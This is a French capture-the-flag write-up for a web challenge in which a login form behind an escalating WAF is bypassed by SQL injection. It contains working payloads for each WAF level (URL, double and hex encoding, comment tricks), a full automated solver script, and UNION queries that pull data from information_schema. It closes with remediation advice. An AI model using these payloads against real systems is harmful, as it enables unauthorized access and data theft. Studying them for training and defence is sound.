# SQLi Fortress

| Champ | Valeur |
|-------|--------|
| **Catégorie** | Web |
| **Points** | 300 |
| **Difficulté** | HARD |
| **Auteur** | 610s |

## Description

Page d'authentification SQL protégée par un **WAF (Web Application Firewall) multi-niveaux**. Le niveau du WAF augmente à chaque tentative détectée, nécessitant d'escalader progressivement les techniques d'encodage pour bypasser chaque niveau.

## Concept clé

Le WAF analyse la requête textuellement et monte en niveau de sensibilité à chaque détection. Les techniques d'encodage permettent de masquer les patterns SQL au filtre :

| Niveau WAF | Bloque | Bypass |
|------------|--------|--------|
| 1 | `'`, `OR`, `--` | Encodage URL (`%27`) |
| 2 | Encodage URL simple | Double encodage (`%2527`) |
| 3 | Doubles encodages | Encodage hex SQL (`0x27`) |
| 4 | Encodage hex | Unicode / caractères alternatifs |
| 5 | Tout précédent | Combinaison + commentaires SQL alternatifs |

## Reconnaissance

```bash
# Test de base
curl -X POST "http://ctf.ndh.local/login" \
  -d "username=admin&password=' OR '1'='1"
# → 403 Forbidden + X-WAF-Level: 1

# Regarder les headers de réponse
curl -I "http://ctf.ndh.local/login"
# X-WAF-Level: 1
# X-WAF-Vendor: NDH-Custom-WAF/2.0

# Tester les paramètres avec un caractère innocent
curl -X POST "http://ctf.ndh.local/login" \
  -d "username=admin&password=test" -v
# → 200 (message "Invalid credentials")
```

## Exploitation progressive

### Niveau 1 - Encodage URL simple

```python
import requests

TARGET = 'http://ctf.ndh.local/login'

# Niveau 1 : encodage URL de la quote
payload = {
    'username': 'admin',
    'password': '%27 OR %271%27=%271'
}
r = requests.post(TARGET, data=payload)
print(f"L1: {r.status_code} - WAF: {r.headers.get('X-WAF-Level', '?')}")
```

### Niveau 2 - Double encodage

```python
# %27 → %2527 (le WAF décode une fois, passe ; le serveur décode deux fois)
payload = {
    'username': 'admin',
    'password': "%2527 OR %25271%2527=%2527"
}
```

### Niveau 3 - Encodage hexadécimal SQL

```python
# ' → 0x27 (syntaxe SQL pour le caractère quote)
# OR 1=1 → OR 0x31=0x31
payload = {
    'username': 'admin',
    'password': "0x61 OR 0x31=0x31-- -"   # a OR 1=1
}
```

### Niveau 4 - Commentaires alternatifs et Unicode

```python
# Commentaire SQL : -- devient /*!*/  ou #
# Espaces : %09 (tab), %0a (newline), /**/ (commentaire)
payload = {
    'username': 'admin',
    'password': "1'/**/OR/**/1=1#"
}
```

### Solver automatique complet

```python
#!/usr/bin/env python3
"""
Exploit - SQLi Fortress (NDH CTF)
WAF bypass progressif pour SQLi UNION-based.
"""

import requests
import urllib.parse

TARGET = 'http://ctf.ndh.local/login'
session = requests.Session()

def try_login(username, password, raw=False):
    """Tenter une connexion. raw=True : pas d'encodage supplémentaire."""
    if raw:
        r = session.post(TARGET, data={'username': username, 'password': password})
    else:
        r = session.post(TARGET, data={
            'username': urllib.parse.quote(username),
            'password': urllib.parse.quote(password)
        })
    waf_level = r.headers.get('X-WAF-Level', '0')
    return r.status_code, waf_level, r.text

# Payloads par niveau de WAF
PAYLOADS = [
    # Niveau 1 : basique
    "' OR '1'='1'-- -",
    # Niveau 2 : encodage URL
    "%27 OR %271%27=%271",
    # Niveau 3 : double encodage
    "%2527 OR %25271%2527=%2527",
    # Niveau 4 : hex SQL
    "0x61 OR 0x31=0x31-- -",
    # Niveau 5 : commentaires alternatifs + newlines
    "1'/**/OR/**/(1)=(1)#",
    "1'%0aOR%0a'1'='1",
    # Niveau 6 : UNION-based pour extraction de données
    "' UNION SELECT 1,flag,3 FROM flags-- -",
    "' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -",
]

# Trouver le premier payload qui bypass le WAF
for payload in PAYLOADS:
    status, waf, body = try_login('admin', payload, raw=True)
    print(f"Payload: {payload[:40]!r:45} → HTTP {status} WAF={waf}")
    if status == 200 and 'Invalid' not in body:
        print(f"[+] Bypass réussi !")
        if 'NDH{' in body:
            import re
            flag = re.search(r'NDH\{[^}]+\}', body)
            print(f"[+] Flag : {flag.group()}")
        break
```

### Extraction du flag par SQLi UNION

```python
# Une fois le WAF bypassé :
# Identifier le nombre de colonnes
for n in range(1, 10):
    cols = ','.join(['NULL'] * n)
    status, waf, body = try_login('admin',
        f"' UNION SELECT {cols}-- -", raw=True)
    if 'Internal' not in body and status == 200:
        print(f"[*] {n} colonnes détectées")
        break

# Extraire les tables
status, waf, body = try_login('admin',
    "' UNION SELECT 1,GROUP_CONCAT(table_name),3 "
    "FROM information_schema.tables "
    "WHERE table_schema=database()-- -",
    raw=True)
print(f"[*] Tables : {body}")

# Extraire le flag
status, waf, body = try_login('admin',
    "' UNION SELECT 1,flag,3 FROM flags LIMIT 1-- -",
    raw=True)
print(f"[+] Flag : {body}")
```

## Remédiation

| Problème | Solution |
|----------|----------|
| Requête SQL non paramétrée | Utiliser des **requêtes préparées** / **ORM** (PDO, SQLAlchemy, Hibernate) |
| WAF comme seule protection | Le WAF est un complément, jamais un substitut aux requêtes paramétrées |
| Messages d'erreur informatifs | Afficher des erreurs génériques côté utilisateur |

## Outils utilisés

- Burp Suite (analyse des headers WAF)
- Python 3 (`requests`)
- sqlmap avec tamper scripts (optionnel)

## Flag

```text
NDH{...}
```
